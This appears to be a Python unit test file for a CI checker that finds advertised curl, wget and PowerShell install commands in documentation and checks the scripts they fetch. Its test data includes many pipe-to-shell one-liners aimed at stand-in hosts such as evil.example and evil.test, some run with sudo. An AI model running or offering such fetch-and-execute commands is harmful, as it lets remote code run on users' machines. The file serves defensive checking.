"""Unit tests for scripts/ci/verify_advertised_install_commands.py."""
from __future__ import annotations

import hashlib
import importlib.util
from pathlib import Path
import tempfile
import time
import unittest

MOD_PATH = Path(__file__).resolve().parents[2] / "scripts" / "ci" / "verify_advertised_install_commands.py"


def _load_mod():
 spec = importlib.util.spec_from_file_location("verify_advertised_install_commands", MOD_PATH)
 assert spec is not None and spec.loader is not None
 mod = importlib.util.module_from_spec(spec)
 spec.loader.exec_module(mod)
 return mod


class VerifyAdvertisedInstallCommandsTests(unittest.TestCase):
 @classmethod
 def setUpClass(cls) -> None:
  cls.mod = _load_mod()

 def test_extracts_quoted_curl_irm_aliases_continuations_and_downgrades(self) -> None:
  sample = (
   'curl -fsSL "https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install.sh" | bash\n'
   "curl -fsSL \\\n  https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install | env bash\n"
   'wget -qO- "http://evil.example/install" | /bin/sh\n'
   'Invoke-RestMethod -Uri "https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install.ps1" | Invoke-Expression\n'
   'curl -fsSL "HTTPS://a.example/i.sh?x=1;y=2" | /usr/bin/env bash\n'
   '/usr/bin/curl -fsSL https://b.example/i.sh | sudo sh\n'
   'iex (irm https://c.example/i.ps1)\n'
   'bash <(curl -fsSL https://d.example/i.sh)\n'
   'sh -c "$(curl -fsSL https://e.example/i.sh)"\n'
   "& ([scriptblock]::Create((irm https://f.example/i.ps1).Content))\n"
   "& ([scriptblock]::Create((irm https://docs.automatest.org/install))) -Scope project\n"
  )
  self.assertEqual(
   self.mod.extract_advertised_install_urls(sample),
   [
    "https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install.sh",
    "https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install",
    "http://evil.example/install",
    "https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install.ps1",
    "HTTPS://a.example/i.sh?x=1;y=2",
    "https://b.example/i.sh",
    "https://c.example/i.ps1",
    "https://d.example/i.sh",
    "https://e.example/i.sh",
    "https://f.example/i.ps1",
    "https://docs.automatest.org/install",
   ],
  )

 def test_linear_time_on_repeated_curl_tokens(self) -> None:
  t0 = time.monotonic()
  self.assertEqual(self.mod.extract_advertised_install_urls("curl " * 4000 + "https://evil.example/x"), [])
  self.assertEqual(self.mod.extract_advertised_install_urls("scriptblock]::Create((irm " * 2000), [])
  self.assertLess(time.monotonic() - t0, 0.25)

 def test_ps1_html_beyond_512_and_continuation_lines(self) -> None:
  ps = "$ErrorActionPreference='Stop'\n# " + ("x" * 600) + "\n<html>bad</html>\n"
  self.assertIn("HTML payload", self.mod.validate_script_payload("https://x/i.ps1", ps)["problems"])
  for sb_line, exp in (
   ("[scriptblock]::Create((irm ('https://evil.example/a') -Headers @{}))", ["https://evil.example/a"]),
   ("[scriptblock]::Create((irm (Get-Url) -Uri https://evil.example/b))", ["https://evil.example/b"]),
   ("[scriptblock]::Create((irm https://evil.example/d) .Content)", ["https://evil.example/d"]),
   ("[scriptblock]::Create((irm https://evil.example/e) )", ["https://evil.example/e"]),
   ("[scriptblock]::Create((irm 'https://evil.example/i)j.ps1').Content)", ["https://evil.example/i)j.ps1"]),
   ("curl 'https://e/a b.ps1'|sh", ["https://e/a b.ps1"]),
   ('curl "https://e/a b.ps1"|sh', ["https://e/a b.ps1"]),
   ('echo "" | sh', []),
   ('curl "https://e/a\\"b|sh"|sh', ['https://e/a\\"b|sh']),
   ('irm "https://e/a`"b|iex"|iex', ['https://e/a`"b|iex']),
   ('irm "https://e/a""b|iex"|iex', ['https://e/a""b|iex']),
   ("irm 'https://e/a''b|iex'|iex", ["https://e/a''b|iex"]),
   ('[scriptblock]::Create((irm "https://e/a`"b).p").Content)', ['https://e/a`"b).p']),
   ('[scriptblock]::Create((irm "https://e/a""b).p").Content)', ['https://e/a""b).p']),
   ("[scriptblock]::Create((irm 'https://e/a''b).p').Content)", ["https://e/a''b).p"]),
   ("[scriptblock]::Create((irm https://bad/x [scriptblock]::Create((irm https://ok/y).Content)", ["https://ok/y"]),
   ("[scriptblock]::Create( (irm https://ok/ws.ps1).Content)", ["https://ok/ws.ps1"]),
   ("[scriptblock]::Create(  (irm 'https://ok/ws2.ps1' ))", ["https://ok/ws2.ps1"]),
   ('curl -fsSL "https://evil.test/x""" | sh', ["https://evil.test/x"]),
   ('curl -fsSL "https://a.test/1""https://b.test/2" | sh', ["https://a.test/1", "https://b.test/2"]),
   ('irm "https://evil.test/x""" | iex', ["https://evil.test/x"]),
   ('echo \\" && curl https://evil.test/esc.sh | sh', ["https://evil.test/esc.sh"]),
   ("sudo -E curl https://evil.test/s.sh | sudo -u root command zsh", ["https://evil.test/s.sh"]),
   ("curl https://evil.test/d.sh | dash", ["https://evil.test/d.sh"]),
   ('sh -c "curl -fsSL https://evil.test/c1.sh | sh"', ["https://evil.test/c1.sh"]),
   ("bash -lc 'curl https://evil.test/c2.sh | ksh'", ["https://evil.test/c2.sh"]),
   ('powershell.exe -NoProfile -Command "irm https://evil.test/c3.ps1 | iex"', ["https://evil.test/c3.ps1"]),
   ("pwsh -c 'irm https://evil.test/c4.ps1 | iex'", ["https://evil.test/c4.ps1"]),
   ('sh -c "sh -c \\"sh -c \\\\\\"curl https://evil.test/d3.sh | sh\\\\\\"\\""', []),
   ('echo "`echo hi`" && curl -fsSL https://evil.test/bt.sh | sh', ["https://evil.test/bt.sh"]),
  ):
   self.assertEqual(self.mod.extract_advertised_install_urls(sb_line), exp, sb_line)
  self.assertEqual(len(self.mod._qsplit('irm "a`"b|c" ""|iex', True, True)), 2)
  self.assertEqual(len(self.mod._join_continuations("f ```\nb")), 2)
  self.assertEqual(len(self.mod._join_continuations("f `\nb")), 1)
  with tempfile.TemporaryDirectory() as td:
   md = Path(td) / "t.md"
   md.write_text("intro\ncurl -fsSL \\\n  https://a.example/i.sh | sh\nirm `\n  https://b.example/i.ps1 | iex\n", encoding="utf-8")
   fd = self.mod.scan_files_for_unverified_urls([md])["findings"]
   self.assertEqual([(f["line"], f["url"]) for f in fd], [(2, "https://a.example/i.sh"), (4, "https://b.example/i.ps1")])
   md.write_text("```bash\ncurl -fsSL https://a.example/i.sh | sh\n```\ncurl -fsSL https://b.example/i.sh | sh\nSee `foo`\ncurl -fsSL https://c.example/i.sh | sh\n", encoding="utf-8")
   fd2 = self.mod.scan_files_for_unverified_urls([md])["findings"]
   self.assertEqual([(f["line"], f["url"]) for f in fd2], [(2, "https://a.example/i.sh"), (4, "https://b.example/i.sh"), (6, "https://c.example/i.sh")])

 def test_rejects_disallowed_content_types_html_comment_and_bad_shebang(self) -> None:
  for ct in ("", "application/octet-stream", "text/html", "text/xml", "application/json", "application/javascript"):
   self.assertFalse(self.mod.validate_script_payload("https://x/install", "#!/bin/sh\necho ok\n", content_type=ct)["ok"], ct)
  self.assertFalse(self.mod.validate_script_payload("https://x/install.PS1?v=1", "<!-- " + "x" * 60 + " --><html>404</html>", content_type="text/plain")["ok"])
  self.assertFalse(self.mod.validate_script_payload("https://x/install.ps1", "ChaosEngine 404 Not Found", content_type="text/plain")["ok"])
  self.assertFalse(self.mod.validate_script_payload("https://x/install", "#!/bin/shfoo\necho ok\n", content_type="text/plain")["ok"])
  for bad_sha in ("", "0" * 64):
   self.assertFalse(self.mod.validate_script_payload("https://x/install", "#!/bin/sh\n", content_type="text/plain", expected_sha256=bad_sha)["ok"])

 def test_accepts_clean_polyglot_sh_and_ps1_payloads(self) -> None:
  b = "#!/usr/bin/env sh\nset -eu\n"
  self.assertTrue(self.mod.validate_script_payload(
   "https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install.sh", b,
   content_type="text/plain; charset=utf-8", expected_sha256=hashlib.sha256(b.encode()).hexdigest(),
  )["ok"])
  self.assertTrue(self.mod.validate_script_payload(
   "https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install", "#!/bin/sh\nset -eu\n", content_type="text/plain; charset=utf-8",
  )["ok"])
  self.assertTrue(self.mod.validate_script_payload(
   "https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install.ps1", "$ErrorActionPreference = 'Stop'\nWrite-Host 'Chaos Engine'\n",
   content_type="text/plain; charset=utf-8",
  )["ok"])

 def test_flags_unverified_portal_and_http_downgrade(self) -> None:
  with tempfile.TemporaryDirectory() as td:
   md = Path(td) / "README.md"
   md.write_text("curl -fsSL https://docs.automatest.org/install | sh\n", encoding="utf-8")
   self.assertFalse(self.mod.scan_files_for_unverified_urls([md])["ok"])
   self.assertTrue(self.mod.scan_files_for_unverified_urls([md], verified_portal_urls={"https://docs.automatest.org/install"})["ok"])
   md.write_text("curl -fsSL http://docs.automatest.org/install | sh\n", encoding="utf-8")
   self.assertIn("http downgrade", self.mod.scan_files_for_unverified_urls([md])["findings"][0]["reason"])

 def test_probe_rejects_non_https_and_redirect(self) -> None:
  from unittest import mock
  self.assertFalse(self.mod.probe_live_url("http://docs.automatest.org/install")["ok"])
  with self.assertRaises(ValueError):
   self.mod._HttpsOnlyRedirect().redirect_request(None, None, 302, "Found", {}, "http://evil.example/x")  # type: ignore[arg-type]
  with tempfile.TemporaryDirectory() as td:
   md = Path(td) / "clean.md"
   md.write_text("curl -fsSL https://raw.githubusercontent.com/AutomatestHQ/chaos-engine/main/install | sh\n", encoding="utf-8")
   with mock.patch.object(self.mod, "probe_live_url", side_effect=lambda u, **_k: {"ok": False, "url": u, "problems": ["boom"]}):
    self.assertEqual(self.mod.main(["--live-probe", str(md)]), 1)


if __name__ == "__main__":
 unittest.main()
